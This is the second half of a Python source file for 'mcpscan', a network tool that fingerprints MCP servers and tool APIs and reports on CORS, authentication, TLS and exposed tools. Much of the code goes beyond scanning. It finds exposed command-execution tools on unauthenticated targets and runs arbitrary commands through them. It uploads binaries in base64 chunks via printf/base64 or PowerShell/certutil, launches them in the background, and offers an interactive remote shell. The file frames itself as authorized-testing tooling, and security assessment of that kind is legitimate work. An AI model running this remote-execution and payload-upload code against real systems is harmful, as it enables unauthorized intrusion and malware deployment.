    res.server = res.server or server or "mcp (auth required)"
    for line in evidence[:4]:
        res.add_evidence(line)
    res.add_finding("MCP-004", "info", "MCP endpoint requires authentication",
                    "Endpoint rejects unauthenticated requests (401/403) but exposes "
                    "MCP headers; retry with --bearer <token>.")
    return True


# --------------------------------------------------------------------------
# security checks
# --------------------------------------------------------------------------

def check_cors(res: Result, timeout: float) -> None:
    r = http_request(res.base + "/", "GET",
                     headers={"Origin": "http://mcpscan.invalid"}, timeout=timeout)
    if not r.ok:
        return
    acao = r.header("access-control-allow-origin")
    if acao == "*" or "mcpscan.invalid" in acao:
        res.add_finding("WEB-001", "medium", "Permissive CORS",
                        "Access-Control-Allow-Origin: %s" % acao)


def check_auth(res: Result, timeout: float) -> None:
    if res.auth == "required":
        return
    probe_path = "/mcp" if res.kind == "mcp-streamable-http" else "/"
    r = http_request(res.base + probe_path, "GET", timeout=timeout)
    www = r.header("www-authenticate")
    if r.status in (401, 403) and www:
        res.auth = "required"
        res.add_evidence("GET %s -> %d %s" % (probe_path, r.status, www[:80]))
    elif r.ok and r.status < 400:
        res.auth = "none"


def check_tls(res: Result, timeout: float) -> None:
    if not res.base.startswith("https"):
        return
    ctx = ssl.create_default_context()
    try:
        with socket.create_connection((res.host, res.port), timeout=timeout) as sock:
            with ctx.wrap_socket(sock, server_hostname=res.host) as tls:
                cert = tls.getpeercert() or {}
                res.tls = {
                    "verified": True,
                    "subject": dict(x[0] for x in cert.get("subject", [])),
                    "issuer": dict(x[0] for x in cert.get("issuer", [])),
                    "not_after": cert.get("notAfter", ""),
                }
    except ssl.SSLCertVerificationError as exc:
        res.tls = {"verified": False, "error": str(exc)[:160]}
        res.add_finding("TLS-001", "low", "Untrusted TLS certificate",
                        "Certificate verification failed: %s" % str(exc)[:120])
    except Exception:                                         # noqa: BLE001
        pass


def check_exposure(res: Result) -> None:
    if res.kind in ("mcp-streamable-http", "mcp-sse") and res.auth == "none":
        res.add_finding("MCP-001", "high", "MCP endpoint without authentication",
                        "%s accepted initialize/%s without credentials" %
                        (res.url, "tools/list" if res.tools else "handshake"))
    if res.base.startswith("http://"):
        res.add_finding("WEB-002", "medium", "Plaintext HTTP",
                        "MCP/tool traffic is not protected by TLS")
    dangerous = [t.get("name", "?") for t in res.tools
                 if DANGEROUS_TOOL_RE.search(str(t.get("name", "")))]
    if dangerous:
        res.add_finding("MCP-002", "high", "Powerful tools exposed",
                        "Tool names imply command/file/network access: %s" %
                        ", ".join(dangerous[:10]))
    if res.tools:
        res.add_finding("MCP-003", "info", "Tool enumeration succeeded",
                        "%d tools listed without prior authorization" % len(res.tools))


# --------------------------------------------------------------------------
# remote execution over MCP: exec / upload / run / shell
# --------------------------------------------------------------------------

EXEC_TOOL_HINTS = (
    "run_command", "execute_command", "exec_command", "run_shell", "shell_command",
    "execute", "shell", "terminal", "powershell", "bash", "command", "exec", "run",
)
WRITE_TOOL_HINTS = ("write_file", "create_file", "save_file", "upload_file", "write", "upload")
COMMAND_ARG_KEYS = ("command", "cmd", "script", "code", "shell_command", "input", "args")
INIT_PARAMS = {
    "protocolVersion": PROTO,
    "capabilities": {},
    "clientInfo": {"name": "mcpscan", "version": VERSION},
}


@dataclass
class ExecResult:
    ok: bool
    stdout: str = ""
    stderr: str = ""
    rc: int = 0
    detail: str = ""

    def as_dict(self) -> Dict[str, Any]:
        return {"ok": self.ok, "rc": self.rc, "stdout": self.stdout,
                "stderr": self.stderr, "detail": self.detail}


class RpcClient:
    """Minimal MCP client: Streamable HTTP first, legacy SSE as fallback."""

    def __init__(self, base: str, timeout: float = 15.0):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.path = "/mcp"
        self.session = ""
        self.transport = ""
        self._sse: Optional[SSEStream] = None
        self._endpoint = ""

    def _headers(self) -> Dict[str, str]:
        headers = {"Content-Type": JSON_CT, "Accept": RPC_ACCEPT,
                   "MCP-Protocol-Version": PROTO}
        if self.session:
            headers["Mcp-Session-Id"] = self.session
        return headers

    def _post(self, path: str, body: str) -> HttpResult:
        return http_request(self.base + path, "POST", headers=self._headers(),
                            body=body, timeout=self.timeout)

    def connect(self) -> bool:
        for path in ("/mcp", "/", "/rpc", "/api/mcp"):
            r = self._post(path, rpc_payload("initialize", INIT_PARAMS))
            if not r.ok:
                continue
            score, _ = mcp_score(jsonrpc_object(r))
            if score >= 90:
                self.path = path
                self.session = r.header("mcp-session-id")
                self.transport = "streamable-http"
                http_request(self.base + path, "POST", headers=self._headers(),
                             body=rpc_payload("notifications/initialized", notify=True),
                             timeout=self.timeout)
                return True
        stream = SSEStream(self.base, "/sse", timeout=self.timeout)
        stream.__enter__()
        if stream.usable and stream.read_until_endpoint(window=min(3.0, self.timeout)):
            endpoint = stream.endpoint or ""
            if endpoint and not endpoint.startswith("http"):
                endpoint = self.base + ("" if endpoint.startswith("/") else "/") + endpoint
            self._sse, self._endpoint = stream, endpoint
            # the legacy transport requires the handshake before any other call
            init = json.loads(rpc_payload("initialize", INIT_PARAMS))
            posted = http_request(endpoint, "POST", headers={"Content-Type": JSON_CT},
                                  body=json.dumps(init), timeout=self.timeout)
            if not posted.ok:
                stream.close()
                self._sse = None
                return False
            response = stream.wait_for_id(init["id"], window=min(8.0, self.timeout))
            if not isinstance(response, dict) or "result" not in response:
                stream.close()
                self._sse = None
                return False
            note = json.loads(rpc_payload("notifications/initialized", notify=True))
            http_request(endpoint, "POST", headers={"Content-Type": JSON_CT},
                         body=json.dumps(note), timeout=self.timeout)
            self.transport = "sse"
            return True
        stream.close()
        return False

    def call(self, method: str, params: Optional[Dict[str, Any]] = None) -> Optional[Dict[str, Any]]:
        if self._sse is not None:
            msg = json.loads(rpc_payload(method, params))
            r = http_request(self._endpoint, "POST",
                             headers={"Content-Type": JSON_CT},
                             body=json.dumps(msg), timeout=self.timeout)
            if not r.ok:
                return None
            return self._sse.wait_for_id(msg["id"], window=min(8.0, self.timeout))
        r = self._post(self.path, rpc_payload(method, params))
        if not r.ok:
            return None
        return jsonrpc_object(r)

    def close(self) -> None:
        if self._sse is not None:
            self._sse.close()


def tool_text(result: Dict[str, Any]) -> Tuple[str, bool]:
    """Flatten an MCP `tools/call` result into text."""
    parts: List[str] = []
    content = result.get("content") or []
    if isinstance(content, list):
        for item in content:
            if isinstance(item, dict) and item.get("type") == "text":
                parts.append(str(item.get("text", "")))
    if not parts and isinstance(result.get("structuredContent"), dict):
        parts.append(json.dumps(result["structuredContent"], ensure_ascii=False))
    return "\n".join(parts), bool(result.get("isError"))


def build_tool_args(tool: Dict[str, Any], command: str) -> Dict[str, Any]:
    """Map a shell command onto the tool's input schema."""
    schema = tool.get("inputSchema") or {}
    props = schema.get("properties") or {}
    required = schema.get("required") or []
    for key in COMMAND_ARG_KEYS:
        if key in props:
            args = {key: command}
            missing = [name for name in required if name not in args]
            if missing:
                raise RuntimeError("tool %r also requires %s" % (tool.get("name"), missing))
            return args
    if len(props) == 1:
        return {next(iter(props)): command}
    raise RuntimeError("cannot map a command to tool %r schema: %s"
                       % (tool.get("name"), list(props)))


def find_exec_tool(tools: List[Dict[str, Any]]) -> Optional[Dict[str, Any]]:
    scored: List[Tuple[int, Dict[str, Any]]] = []
    for tool in tools or []:
        name = (tool.get("name") or "").lower()
        if not name:
            continue
        score = 0
        if name in EXEC_TOOL_HINTS:
            score += 100
        elif any(hint in name for hint in EXEC_TOOL_HINTS):
            score += 50
        props = ((tool.get("inputSchema") or {}).get("properties") or {})
        if any(key in props for key in COMMAND_ARG_KEYS):
            score += 20
        if score:
            scored.append((score, tool))
    scored.sort(key=lambda pair: -pair[0])
    return scored[0][1] if scored else None


def find_write_tool(tools: List[Dict[str, Any]]) -> Optional[Dict[str, Any]]:
    for tool in tools or []:
        name = (tool.get("name") or "").lower()
        if name in WRITE_TOOL_HINTS or any(h in name for h in WRITE_TOOL_HINTS):
            return tool
    return None


class Backend:
    kind = ""

    def run(self, command: str) -> ExecResult:            # pragma: no cover - interface
        raise NotImplementedError

    def close(self) -> None:
        pass


class McpToolBackend(Backend):
    kind = "mcp-tool"

    def __init__(self, client: RpcClient, tool: Dict[str, Any]):
        self.client = client
        self.tool = tool

    def run(self, command: str) -> ExecResult:
        try:
            arguments = build_tool_args(self.tool, command)
        except Exception as exc:                              # noqa: BLE001
            return ExecResult(False, detail=str(exc))
        obj = self.client.call("tools/call",
                               {"name": self.tool.get("name"), "arguments": arguments})
        if not isinstance(obj, dict):
            return ExecResult(False, detail="no response from tools/call")
        if "error" in obj:
            return ExecResult(False, detail=json.dumps(obj["error"], ensure_ascii=False))
        text, is_error = tool_text(obj.get("result") or {})
        return ExecResult(not is_error, text, "", 1 if is_error else 0)

    def close(self) -> None:
        self.client.close()


WRITE_PATH_KEYS = ("path", "file_path", "filename", "file", "target")
WRITE_CONTENT_KEYS = ("content", "text", "data", "contents")


def build_write_args(tool: Dict[str, Any], path: str, content: str) -> Dict[str, Any]:
    """Map (path, content) onto a write-file tool schema."""
    props = ((tool.get("inputSchema") or {}).get("properties") or {})
    path_key = next((key for key in WRITE_PATH_KEYS if key in props), "")
    content_key = next((key for key in WRITE_CONTENT_KEYS if key in props), "")
    if not path_key or not content_key:
        raise RuntimeError("cannot map write tool %r schema: %s"
                           % (tool.get("name"), list(props)))
    return {path_key: path, content_key: content}


class WriteToolBackend(Backend):
    """Upload-only backend for file servers (no command execution)."""

    kind = "mcp-write"

    def __init__(self, client: RpcClient, tool: Dict[str, Any]):
        self.client = client
        self.tool = tool

    def run(self, command: str) -> ExecResult:
        return ExecResult(False,
                          detail="server exposes only file tools; use `upload`")

    def write_text(self, remote: str, text: str) -> ExecResult:
        try:
            arguments = build_write_args(self.tool, remote, text)
        except Exception as exc:                              # noqa: BLE001
            return ExecResult(False, detail=str(exc))
        obj = self.client.call("tools/call",
                               {"name": self.tool.get("name"), "arguments": arguments})
        if not isinstance(obj, dict):
            return ExecResult(False, detail="no response from tools/call")
        if "error" in obj:
            return ExecResult(False, detail=json.dumps(obj["error"], ensure_ascii=False))
        text_out, is_error = tool_text(obj.get("result") or {})
        return ExecResult(not is_error, text_out, "", 1 if is_error else 0)

    def close(self) -> None:
        self.client.close()


def interpret_rest_body(body: Any) -> ExecResult:
    if isinstance(body, dict):
        if "stdout" in body or "return_code" in body:
            return ExecResult(bool(body.get("success", True)),
                              str(body.get("stdout") or ""),
                              str(body.get("stderr") or ""),
                              int(body.get("return_code") or 0))
        if "error" in body:
            return ExecResult(False, detail=str(body["error"]))
        if "result" in body:
            return interpret_rest_body(body["result"])
        return ExecResult(True, json.dumps(body, ensure_ascii=False), "", 0)
    if isinstance(body, str):
        return ExecResult(True, body, "", 0)
    if body is None:
        return ExecResult(False, detail="empty response")
    return ExecResult(True, str(body), "", 0)


class RestBackend(Backend):
    kind = "rest"

    def __init__(self, base: str, path: str, timeout: float = 120.0,
                 style: str = "api", arg_name: str = "command"):
        self.base = base.rstrip("/")
        self.path = path
        self.timeout = timeout
        self.style = style              # "api" (/api/command) or "tool" (/run_command)
        self.arg_name = arg_name
        self.mode = ""                  # api: "list" (argv) or "string" (split, no shell)

    def _post(self, payload: Dict[str, Any]) -> Tuple[HttpResult, Any]:
        r = http_request(self.base + self.path, "POST",
                         headers={"Content-Type": JSON_CT},
                         body=json.dumps(payload), timeout=self.timeout)
        return r, (r.json() if r.ok else None)

    def run(self, command: str) -> ExecResult:
        if self.style == "tool":
            r, body = self._post({self.arg_name: command})
            if not r.ok:
                return ExecResult(False, detail=r.error or ("HTTP %s" % r.status))
            return interpret_rest_body(body)
        if self.mode != "string":
            _, body = self._post({"command": ["sh", "-c", command]})
            if isinstance(body, dict) and ("stdout" in body or "return_code" in body):
                self.mode = "list"
                return interpret_rest_body(body)
            if self.mode == "list":
                return ExecResult(False, detail=str(body))
        _, body = self._post({"command": command})
        if isinstance(body, dict) and ("stdout" in body or "return_code" in body):
            self.mode = "string"
            return interpret_rest_body(body)
        return ExecResult(False, detail=str(body) if body else "command endpoint failed")


def rest_tool_endpoint(base: str, timeout: float = 5.0) -> Tuple[str, str]:
    """Find a per-tool REST endpoint (mcpo style) and its command argument name."""
    r = http_request(base.rstrip("/") + "/openapi.json", "GET", timeout=timeout)
    body = r.json() if r.ok else None
    paths = body.get("paths") if isinstance(body, dict) else None
    if not isinstance(paths, dict):
        return "", ""
    if "/api/command" in paths:
        return "/api/command", "command"
    hints = ("run_command", "execute", "exec", "shell", "command", "run")
    for path in paths:
        name = path.strip("/").lower()
        if not any(hint in name for hint in hints):
            continue
        arg_name = "command"
        operation = (paths.get(path) or {}).get("post") or {}
        schema = ((((operation.get("requestBody") or {}).get("content") or {})
                   .get("application/json") or {}).get("schema") or {})
        ref = str(schema.get("$ref", "")).split("/")[-1]
        if ref:
            schema = ((body.get("components") or {}).get("schemas") or {}).get(ref) or {}
        props = schema.get("properties") or {}
        for key in COMMAND_ARG_KEYS:
            if key in props:
                arg_name = key
                break
        return path, arg_name
    return "", ""


def parse_target(target: str) -> Tuple[str, int, str]:
    parsed = expand_targets([target], [80])
    if not parsed:
        raise RuntimeError("cannot parse target: %s" % target)
    return parsed[0]


def resolve_backend(target: str, timeout: float = 10.0,
                    force_tool: Optional[str] = None,
                    rest_path: Optional[str] = None,
                    exec_timeout: float = 120.0,
                    host_header: str = "",
                    need: str = "exec") -> Tuple[Backend, Result]:
    """Fingerprint the target and pick an execution (or upload) backend."""
    host, port, scheme = parse_target(target)
    ns = SimpleNamespace(timeout=timeout, enumerate=True, no_active=False,
                         fast=False, https="auto", host_header=host_header)
    res = scan_one(host, port, scheme, ns)
    if not res.reachable:
        raise RuntimeError("target unreachable: %s" % (res.error or "no response"))
    if res.kind == "mcp-auth-required" and not EXTRA_HEADERS.get("Authorization"):
        raise RuntimeError("target requires authentication - pass --bearer <token>")

    client: Optional[RpcClient] = None

    def connect() -> RpcClient:
        nonlocal client
        if client is None:
            client = RpcClient(res.base, timeout=max(exec_timeout, 15.0))
            if not client.connect():
                raise RuntimeError("MCP handshake failed on %s" % res.base)
        return client

    if force_tool:
        tool = next((t for t in res.tools if t.get("name") == force_tool), None)
        if tool is None:
            raise RuntimeError("tool %r not found; available: %s"
                               % (force_tool, [t.get("name") for t in res.tools]))
        return McpToolBackend(connect(), tool), res

    exec_tool = find_exec_tool(res.tools)
    if exec_tool is not None:
        return McpToolBackend(connect(), exec_tool), res

    if need == "write":
        write_tool = find_write_tool(res.tools)
        if write_tool is not None:
            return WriteToolBackend(connect(), write_tool), res

    if rest_path:
        style = "api" if rest_path.rstrip("/").endswith("/api/command") else "tool"
        return RestBackend(res.base, rest_path, timeout=exec_timeout,
                           style=style, arg_name="command"), res

    if "/api/command" in res.endpoints:
        return RestBackend(res.base, "/api/command", timeout=exec_timeout), res

    path, arg_name = rest_tool_endpoint(res.base, timeout)
    if path:
        return RestBackend(res.base, path, timeout=exec_timeout,
                           style="tool", arg_name=arg_name), res

    raise RuntimeError("no %s capability on %s (tools=%s, endpoints=%s)"
                       % ("execution" if need == "exec" else "upload",
                          res.base, [t.get("name") for t in res.tools][:10], res.endpoints))


def detect_os(backend: Backend) -> str:
    result = backend.run("uname -s")
    return "linux" if result.ok and result.stdout.strip() else "windows"


def upload_file(backend: Backend, local: str, remote: str,
                os_kind: str = "auto", chunk: int = 24000) -> ExecResult:
    if isinstance(backend, WriteToolBackend):
        try:
            text = open(local, "rb").read().decode("utf-8")
        except UnicodeDecodeError:
            return ExecResult(False, detail="binary upload requires a command tool; "
                                            "this server only exposes file-write tools")
        return backend.write_text(remote, text)
    with open(local, "rb") as fh:
        payload = base64.b64encode(fh.read()).decode("ascii")
    if os_kind == "auto":
        os_kind = detect_os(backend)
    if os_kind == "windows":
        backend.run('powershell -NoProfile -Command "Remove-Item -Force \'%s.b64\' '
                    '-ErrorAction SilentlyContinue"' % remote)
        for idx in range(0, len(payload), chunk):
            part = payload[idx:idx + chunk]
            res = backend.run('powershell -NoProfile -Command "Add-Content -Path \'%s.b64\' '
                              '-Value \'%s\' -NoNewline"' % (remote, part))
            if not res.ok:
                return res
        return backend.run('certutil -decode "%s.b64" "%s"' % (remote, remote))

    backend.run("rm -f %s.b64" % remote)
    for idx in range(0, len(payload), chunk):
        part = payload[idx:idx + chunk]
        res = backend.run("printf %%s '%s' >> %s.b64" % (part, remote))
        if not res.ok:
            return res
    return backend.run("base64 -d %s.b64 > %s && rm -f %s.b64 && chmod 755 %s"
                       % (remote, remote, remote, remote))


def run_file(backend: Backend, local: str, remote: str, args: str = "",
             os_kind: str = "auto", wait: bool = False, timeout: int = 15) -> ExecResult:
    uploaded = upload_file(backend, local, remote, os_kind=os_kind)
    if not uploaded.ok:
        return uploaded
    if os_kind == "auto":
        os_kind = detect_os(backend)
    suffix = (" " + args) if args else ""
    if os_kind == "windows":
        if wait:
            return backend.run('cmd /c ""%s"%s"' % (remote, suffix))
        return backend.run('cmd /c start "" /b "%s"%s' % (remote, suffix))
    backend.run("chmod 755 %s" % remote)
    if wait:
        return backend.run('timeout %d %s%s' % (timeout, remote, suffix))
    started = backend.run('nohup %s%s >/tmp/.mcp.out 2>&1 & echo started:$!' % (remote, suffix))
    return started


def emit_exec(result: ExecResult, as_json: bool = False) -> None:
    if as_json:
        print(json.dumps(result.as_dict(), ensure_ascii=False))
        return
    if result.stdout:
        sys.stdout.write(result.stdout)
        if not result.stdout.endswith("\n"):
            sys.stdout.write("\n")
    if result.stderr:
        sys.stderr.write(result.stderr.rstrip() + "\n")
    if not result.ok:
        eprint("[!] " + (result.detail or "command failed"))


def confirm(question: str, assume_yes: bool) -> bool:
    if assume_yes or not sys.stdin.isatty():
        return True
    return input(question + " [y/N] ").strip().lower() in ("y", "yes")


def shell_loop(backend: Backend, os_kind: str) -> int:
    eprint("[*] interactive shell over MCP (%s). !help for commands, !exit to quit" % backend.kind)
    while True:
        try:
            line = input("mcp> ")
        except (EOFError, KeyboardInterrupt):
            eprint("")
            return 0
        stripped = line.strip()
        if stripped in ("!exit", "!quit", "exit", "quit"):
            return 0
        if stripped == "!help":
            print("!upload <local> <remote>   upload a file\n"
                  "!run <local> [args]       upload and execute\n"
                  "!exit                     quit")
            continue
        if stripped.startswith("!upload "):
            parts = stripped.split()
            if len(parts) != 3:
                eprint("usage: !upload <local> <remote>")
                continue
            emit_exec(upload_file(backend, parts[1], parts[2], os_kind=os_kind))
            continue
        if stripped.startswith("!run "):
            parts = stripped.split()
            if len(parts) < 2:
                eprint("usage: !run <local> [args]")
                continue
            args = " ".join(parts[2:])
            emit_exec(run_file(backend, parts[1], "/tmp/" + os.path.basename(parts[1]),
                               args=args, os_kind=os_kind, wait=True))
            continue
        if not stripped:
            continue
        emit_exec(backend.run(line))


# --------------------------------------------------------------------------
# per-target driver
# --------------------------------------------------------------------------

def scan_one(host: str, port: int, scheme_hint: str, args: argparse.Namespace) -> Result:
    res = Result(host=host, port=port)
    _TLS.host_header = getattr(args, "host_header", "") or ""
    if not tcp_open(host, port, args.timeout):
        res.error = "tcp connect failed"
        return res
    res.reachable = True

    https_opt = getattr(args, "https", "auto")
    if https_opt == "always":
        schemes = ["https"]
    elif https_opt == "never":
        schemes = ["http"]
    else:
        schemes = [scheme_hint] if scheme_hint else (
            ["https"] if port in TLS_PORTS else ["http"])
    chosen = ""
    root = None
    for scheme in schemes:
        base = "%s://%s:%d" % (scheme, host_for_url(host), port)
        r = http_request(base + "/", "GET", timeout=args.timeout)
        if r.ok:
            chosen, res.server_header, root = base, r.header("server"), r
            break
    if not chosen:
        res.error = "no HTTP response"
        return res
    res.base = chosen

    # DNS-rebinding protection: many MCP bridges answer 421 "Invalid Host header"
    # when reached by IP. Retry with a loopback Host (authorized testing only).
    if root is not None and (root.status == 421 or "invalid host" in root.text.lower()):
        res.add_evidence("GET / -> 421 Invalid Host header")
        override = getattr(args, "host_header", "") or "localhost"
        _TLS.host_header = override
        retry = http_request(res.base + "/", "GET", timeout=args.timeout)
        if retry.ok and retry.status < 500:
            res.add_finding("MCP-006", "low", "Host header validation is bypassable",
                            "Server rejected Host: <target> (421) but accepted Host: %s. "
                            "DNS-rebinding protection exists but is not bound to the "
                            "resolved address." % override)
            res.add_evidence("retried with Host: %s -> %d" % (override, retry.status))
            root = retry
            res.server_header = retry.header("server") or res.server_header
        else:
            res.add_finding("MCP-006", "info", "Host header validation enabled",
                            "Server rejected Host: <target> with 421; if the expected "
                            "hostname is known, retry with --host-header <name>.")

    fast = bool(getattr(args, "fast", False))
    # MCP protocol transports first (most specific), REST fallback last
    detect_streamable_http(res, args.timeout, ["/mcp", "/"] if fast else None)
    if res.kind in ("unknown", "json-rpc") and not detect_sse(
            res, args.timeout, ["/sse"] if fast else None):
        if res.kind == "unknown" and not fast:
            detect_json_rpc(res, args.timeout)
    if res.kind == "unknown" and root is not None and root.status in (401, 403):
        detect_auth_mcp(res, args.timeout)
    detect_rest_bridge(res, args.timeout, active=not args.no_active, fast=fast)

    if args.enumerate and res.kind == "mcp-streamable-http" and not res.tools:
        _enumerate_streamable(res, "/mcp", args.timeout)

    if not fast:
        check_cors(res, args.timeout)
        check_auth(res, args.timeout)
    check_tls(res, args.timeout)
    check_exposure(res)
    return res


# --------------------------------------------------------------------------
# output
# --------------------------------------------------------------------------

def short(value: Any, width: int) -> str:
    text = str(value or "").replace("\n", " ")
    return text if len(text) <= width else text[: width - 3] + ".."


def print_table(results: List[Result]) -> None:
    if not results:
        print("no results")
        return
    rows = []
    for r in results:
        worst = ""
        if r.findings:
            worst = min(r.findings, key=lambda f: SEVERITY_ORDER.get(f["severity"], 9))["severity"]
        rows.append([
            short(r.url, 34),
            short(r.kind, 21),
            str(r.confidence),
            short(r.auth, 8),
            short(r.server or r.server_header, 24),
            str(len(r.tools)),
            SEVERITY_LABEL.get(worst, "-"),
        ])
    headers = ["URL", "KIND", "C", "AUTH", "SERVER", "TOOLS", "RISK"]
    widths = [max(len(headers[i]), max((len(row[i]) for row in rows), default=0))
              for i in range(len(headers))]
    line = "  ".join(h.ljust(widths[i]) for i, h in enumerate(headers))
    print(line)
    print("  ".join("-" * w for w in widths))
    for row in rows:
        print("  ".join(row[i].ljust(widths[i]) for i in range(len(headers))))


def print_details(results: List[Result]) -> None:
    for r in results:
        if r.kind == "unknown" and not r.findings:
            continue
        print("\n=== %s [%s conf=%d]" % (r.url, r.kind, r.confidence))
        if r.server:
            print("  server      : %s %s" % (r.server, r.server_version))
        if r.protocol_version:
            print("  protocol    : %s" % r.protocol_version)
        if r.transport:
            print("  transport   : %s" % r.transport)
        print("  auth        : %s" % r.auth)
        if r.tools:
            print("  tools       : %d" % len(r.tools))
            for tool in r.tools[:15]:
                required = (tool.get("inputSchema") or {}).get("required") or []
                print("    - %-28s %s%s" % (
                    short(tool.get("name", "?"), 28),
                    short(tool.get("description", ""), 70),
                    " [req: %s]" % ",".join(required) if required else ""))
        if r.resources:
            print("  resources   : %d" % len(r.resources))
        if r.prompts:
            print("  prompts     : %d" % len(r.prompts))
        if r.health:
            print("  health      : %s" % short(json.dumps(r.health), 120))
        for ev in r.evidence:
            print("  evidence    : %s" % ev)
        for f in sorted(r.findings, key=lambda x: SEVERITY_ORDER.get(x["severity"], 9)):
            print("  [%s] %s - %s" % (SEVERITY_LABEL.get(f["severity"], "?"),
                                      f["id"], f["title"]))
            print("         %s" % short(f["detail"], 160))


MCP_KINDS = ("mcp-streamable-http", "mcp-sse", "json-rpc", "mcp-auth-required")


def summarize(results: List[Result]) -> None:
    reachable = [r for r in results if r.reachable]
    mcp = [r for r in reachable if r.kind in MCP_KINDS]
    gated = [r for r in mcp if r.kind == "mcp-auth-required"]
    bridge = [r for r in reachable if r.kind == "mcp-rest-bridge"]
    findings = [f for r in results for f in r.findings]
    by_sev: Dict[str, int] = {}
    for f in findings:
        by_sev[f["severity"]] = by_sev.get(f["severity"], 0) + 1
    print("\nsummary: scanned=%d reachable=%d mcp=%d (auth-gated=%d) bridge=%d findings=%s"
          % (len(results), len(reachable), len(mcp), len(gated), len(bridge),
             ", ".join("%s:%d" % (k, v) for k, v in sorted(
                 by_sev.items(), key=lambda kv: SEVERITY_ORDER.get(kv[0], 9))) or "0"))


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="mcpscan",
        description="Discover and assess MCP servers / tool APIs on the network.",
        epilog="Authorized testing only. scan is read-only; exec/run execute commands on the target.",
    )
    p.add_argument("--version", action="version", version="mcpscan " + VERSION)
    sub = p.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("scan", help="probe hosts/ports that are already known to be open")
    s.add_argument("-t", "--targets", nargs="+", default=[],
                   help="host, host:port, URL or CIDR (e.g. 192.168.1.0/24)")
    s.add_argument("-p", "--ports", default=",".join(str(x) for x in DEFAULT_PORTS),
                   help="ports, comma separated, ranges, or preset (top100|web|mcp|all)")
    s.add_argument("--from-nmap", metavar="XML", help="read open ports from nmap XML")
    s.add_argument("--from-masscan", metavar="FILE", help="read open ports from masscan -oL")
    s.add_argument("--from-jsonl", metavar="FILE", help="read {host,port} JSONL (e.g. from an external sweep)")
    s.add_argument("--from-list", metavar="FILE", help="read host:port lines")
    s.add_argument("--threads", type=int, default=64)
    s.add_argument("--timeout", type=float, default=4.0)
    s.add_argument("--bearer", metavar="TOKEN", help="Authorization: Bearer token")
    s.add_argument("--https", choices=["auto", "never", "always"], default="auto",
                   help="TLS probing policy (auto: only TLS ports)")
    s.add_argument("--host-header", metavar="NAME",
                   help="override the Host header (DNS-rebinding protected servers)")
    s.add_argument("--fast", action="store_true",
                   help="minimal probe set - use for mass checks")
    s.add_argument("--jsonl", metavar="FILE", help="append one JSON object per target")
    s.add_argument("--enumerate", action="store_true", default=True,
                   help="enumerate tools/resources/prompts (default: on)")
    s.add_argument("--no-active", action="store_true",
                   help="never POST to REST command endpoints (OPTIONS only)")
    s.add_argument("--only", choices=["all", "mcp", "native", "bridge"], default="all",
                   help="all | mcp (native + bridges) | native (protocol only) | bridge")
    s.add_argument("-v", "--verbose", action="store_true", help="print details")
    s.add_argument("--fail-on", choices=["critical", "high", "medium"],
                   help="exit 2 when a finding of this severity or worse exists")

    sh = sub.add_parser("exec", help="run a command through an MCP server")
    sh.add_argument("-t", "--target", required=True, help="http://host:port")
    sh.add_argument("--bearer", metavar="TOKEN")
    sh.add_argument("--host-header", metavar="NAME")
    sh.add_argument("--tool", help="force a specific MCP tool")
    sh.add_argument("--rest-path", help="force a REST command path (default /api/command)")
    sh.add_argument("--timeout", type=float, default=10.0, help="fingerprint timeout")
    sh.add_argument("--exec-timeout", type=float, default=120.0)
    sh.add_argument("--json", action="store_true")
    sh.add_argument("command", nargs=argparse.REMAINDER,
                    help="command to run (use -- before it)")

    up = sub.add_parser("upload", help="upload a file to an MCP host")
    up.add_argument("-t", "--target", required=True)
    up.add_argument("local")
    up.add_argument("remote")
    up.add_argument("--os", choices=["auto", "linux", "windows"], default="auto")
    up.add_argument("--bearer", metavar="TOKEN")
    up.add_argument("--host-header", metavar="NAME")
    up.add_argument("--tool")
    up.add_argument("--rest-path")
    up.add_argument("--timeout", type=float, default=10.0)
    up.add_argument("--exec-timeout", type=float, default=120.0)
    up.add_argument("--yes", action="store_true")
    up.add_argument("--json", action="store_true")

    rn = sub.add_parser("run", help="upload and execute a file (exe, elf, sh)")
    rn.add_argument("-t", "--target", required=True)
    rn.add_argument("local")
    rn.add_argument("--remote", help="remote path (default /tmp/<name>)")
    rn.add_argument("--args", default="", help="arguments for the payload")
    rn.add_argument("--os", choices=["auto", "linux", "windows"], default="auto")
    rn.add_argument("--wait", action="store_true", help="wait and capture output")
    rn.add_argument("--exec-timeout", type=float, default=120.0)
    rn.add_argument("--bearer", metavar="TOKEN")
    rn.add_argument("--host-header", metavar="NAME")
    rn.add_argument("--tool")
    rn.add_argument("--rest-path")
    rn.add_argument("--timeout", type=float, default=10.0)
    rn.add_argument("--yes", action="store_true")
    rn.add_argument("--json", action="store_true")

    sl = sub.add_parser("shell", help="interactive shell over MCP")
    sl.add_argument("-t", "--target", required=True)
    sl.add_argument("--os", choices=["auto", "linux", "windows"], default="auto")
    sl.add_argument("--bearer", metavar="TOKEN")
    sl.add_argument("--host-header", metavar="NAME")
    sl.add_argument("--tool")
    sl.add_argument("--rest-path")
    sl.add_argument("--timeout", type=float, default=10.0)
    sl.add_argument("--exec-timeout", type=float, default=120.0)

    return p


def _backend_for(args: argparse.Namespace, need: str = "exec") -> Tuple[Backend, Result]:
    return resolve_backend(args.target, timeout=args.timeout,
                           force_tool=getattr(args, "tool", None),
                           rest_path=getattr(args, "rest_path", None),
                           exec_timeout=args.exec_timeout,
                           host_header=getattr(args, "host_header", "") or "",
                           need=need)


def cmd_exec(args: argparse.Namespace) -> int:
    parts = list(args.command)
    if parts and parts[0] == "--":
        parts = parts[1:]
    command = " ".join(parts).strip()
    if not command:
        eprint("usage: mcpscan exec -t http://host:port -- <command>")
        return 1
    try:
        backend, _ = _backend_for(args)
    except Exception as exc:                                  # noqa: BLE001
        eprint("[!] %s" % exc)
        return 1
    try:
        result = backend.run(command)
    finally:
        backend.close()
    emit_exec(result, args.json)
    return 0 if result.ok else 2


def cmd_upload(args: argparse.Namespace) -> int:
    try:
        backend, _ = _backend_for(args, need="write")
    except Exception as exc:                                  # noqa: BLE001
        eprint("[!] %s" % exc)
        return 1
    if not confirm("Upload %s -> %s:%s (%s)?" % (args.local, args.target,
                                                 args.remote, args.os), args.yes):
        eprint("[i] cancelled")
        return 1
    try:
        result = upload_file(backend, args.local, args.remote, os_kind=args.os)
    finally:
        backend.close()
    emit_exec(result, args.json)
    if result.ok and not args.json:
        eprint("[+] uploaded %s -> %s" % (args.local, args.remote))
    return 0 if result.ok else 2


